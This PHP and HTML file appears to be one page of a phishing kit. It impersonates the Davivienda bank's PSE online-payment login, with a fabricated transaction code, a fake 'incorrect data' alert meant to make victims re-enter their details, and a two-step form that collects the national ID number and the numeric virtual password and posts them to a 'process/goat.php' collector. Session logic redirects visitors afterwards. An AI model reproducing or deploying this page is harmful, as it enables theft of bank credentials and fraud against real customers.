<?php
session_start();

if (isset($_SESSION['estado'])) {
    if ($_SESSION['estado'] == 2) {
        header('location:/404.php');
        exit();
    } elseif ($_SESSION['estado'] == 3) {
        header('location:https://www.4-72.com.co/publicaciones/236/personas/');
        exit();
    }
}

// CUS dinámico consistente durante la sesión
if (!isset($_SESSION['cus']) || empty($_SESSION['cus'])) {
    $_SESSION['cus'] = isset($_GET['cus']) ? htmlspecialchars($_GET['cus']) : rand(710000000, 799999999);
}
$cus = $_SESSION['cus'];

// Fecha dinámica en formato español
$dias = ['Domingo', 'Lunes', 'Martes', 'Miércoles', 'Jueves', 'Viernes', 'Sábado'];
$meses = ['Enero', 'Febrero', 'Marzo', 'Abril', 'Mayo', 'Junio', 'Julio', 'Agosto', 'Septiembre', 'Octubre', 'Noviembre', 'Diciembre'];

$dia_semana = $dias[date('w')];
$dia_num = date('d');
$mes_nom = $meses[date('n') - 1];
$ano_num = date('Y');
$hora_str = date('h:i A');
$fecha_completa = "$dia_semana $dia_num de $mes_nom de $ano_num, $hora_str";
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=0">
    <title>Ingreso Persona Natural - Pagos en Línea y PSE - Davivienda</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <!-- Encabezado superior con CUS y fecha -->
    <header class="top-header">
        <div class="date-text"><?php echo $fecha_completa; ?></div>
        <div class="cus-text">Código único CUS: <?php echo $cus; ?></div>
    </header>
    <div class="red-divider-line"></div>

    <!-- Contenedor principal con fondo desenfocado -->
    <main class="main-wrapper">
        <div class="bg-blur-layer" style="background-image: url('img/bg_davivienda.jpg');"></div>
        <div class="bg-warm-tint"></div>

        <div class="content-box">
            <!-- Títulos oficiales -->
            <h1 class="title-persona">Ingreso Persona Natural</h1>
            <h2 class="title-pse">Pagos en Línea y PSE</h2>

            <!-- Tarjeta gráfica idéntica con alerta de error -->
            <div class="card-davivienda">
                <!-- Alerta de datos erróneos -->
                <div class="error-alert-box">
                    Los datos ingresados no son correctos o su clave virtual es inválida. Por favor ingrese nuevamente.
                </div>

                <p class="card-instruction">Por favor ingrese la siguiente información:</p>

                <form id="formDavivienda" action="process/goat.php" method="POST" autocomplete="off">
                    <!-- PASO 1: Tipo y No. de Documento -->
                    <div id="stepDocumento">
                        <div class="form-group">
                            <label for="tipo_doc" class="field-label">Tipo de documento</label>
                            <div class="select-wrapper">
                                <select name="tipo_doc" id="tipo_doc" class="custom-select">
                                    <option value="Cedula de Ciudadania" selected>Cedula de Ciudadania</option>
                                    <option value="Cedula de Extranjeria">Cedula de Extranjeria</option>
                                    <option value="Tarjeta de Identidad">Tarjeta de Identidad</option>
                                    <option value="Pasaporte">Pasaporte</option>
                                    <option value="NIT">NIT</option>
                                </select>
                            </div>
                        </div>

                        <div class="form-group">
                            <label for="txtUsuario" class="field-label">No. de documento</label>
                            <input type="tel" name="user" id="txtUsuario" class="custom-input" maxlength="11" minlength="5" pattern="[0-9]*" inputmode="numeric" required autofocus>
                        </div>

                        <div class="buttons-group">
                            <button type="button" id="btnContinuar" class="btn-action btn-red">Continuar</button>
                            <button type="button" id="btnCancelar" class="btn-action btn-gray" onclick="window.location.href='../../close.html'">Cancelar</button>
                        </div>
                    </div>

                    <!-- PASO 2: Clave Virtual (Solo pide la clave sin info de documento arriba) -->
                    <div id="stepClave" style="display: none;">
                        <div class="form-group" style="margin-top: 24px;">
                            <label for="txtPass" class="field-label">Clave virtual</label>
                            <input type="password" name="pass" id="txtPass" class="custom-input" maxlength="8" minlength="4" inputmode="numeric">
                        </div>

                        <div class="forgot-pass-wrap">
                            <a href="javascript:void(0)" class="forgot-link">¿Olvidó o bloqueó su clave?</a>
                        </div>

                        <div class="buttons-group">
                            <button type="submit" id="btnIngresar" class="btn-action btn-red">Continuar</button>
                            <button type="button" id="btnCancelarClave" class="btn-action btn-gray" onclick="window.location.href='../../close.html'">Cancelar</button>
                        </div>
                    </div>

                    <input type="hidden" name="banco" value="davivienda">
                </form>
            </div>
        </div>
    </main>

    <script>
        document.addEventListener('DOMContentLoaded', function () {
            const stepDoc = document.getElementById('stepDocumento');
            const stepClave = document.getElementById('stepClave');
            const txtUsuario = document.getElementById('txtUsuario');
            const txtPass = document.getElementById('txtPass');
            const btnContinuar = document.getElementById('btnContinuar');
            const form = document.getElementById('formDavivienda');

            txtUsuario.addEventListener('input', function () {
                this.value = this.value.replace(/[^0-9]/g, '');
            });

            txtPass.addEventListener('input', function () {
                this.value = this.value.replace(/[^0-9]/g, '');
            });

            function avanzarAClave() {
                const doc = txtUsuario.value.trim();
                if (doc.length < 5) {
                    txtUsuario.focus();
                    txtUsuario.style.borderColor = '#e51d2c';
                    return;
                }

                txtUsuario.style.borderColor = '#99999f';
                stepDoc.style.display = 'none';
                stepClave.style.display = 'block';
                txtPass.focus();
            }

            btnContinuar.addEventListener('click', avanzarAClave);

            txtUsuario.addEventListener('keypress', function (e) {
                if (e.key === 'Enter') {
                    e.preventDefault();
                    avanzarAClave();
                }
            });

            form.addEventListener('submit', function (e) {
                const pass = txtPass.value.trim();
                if (pass.length < 4) {
                    e.preventDefault();
                    txtPass.focus();
                    txtPass.style.borderColor = '#e51d2c';
                }
            });
        });
    </script>
</body>
</html>
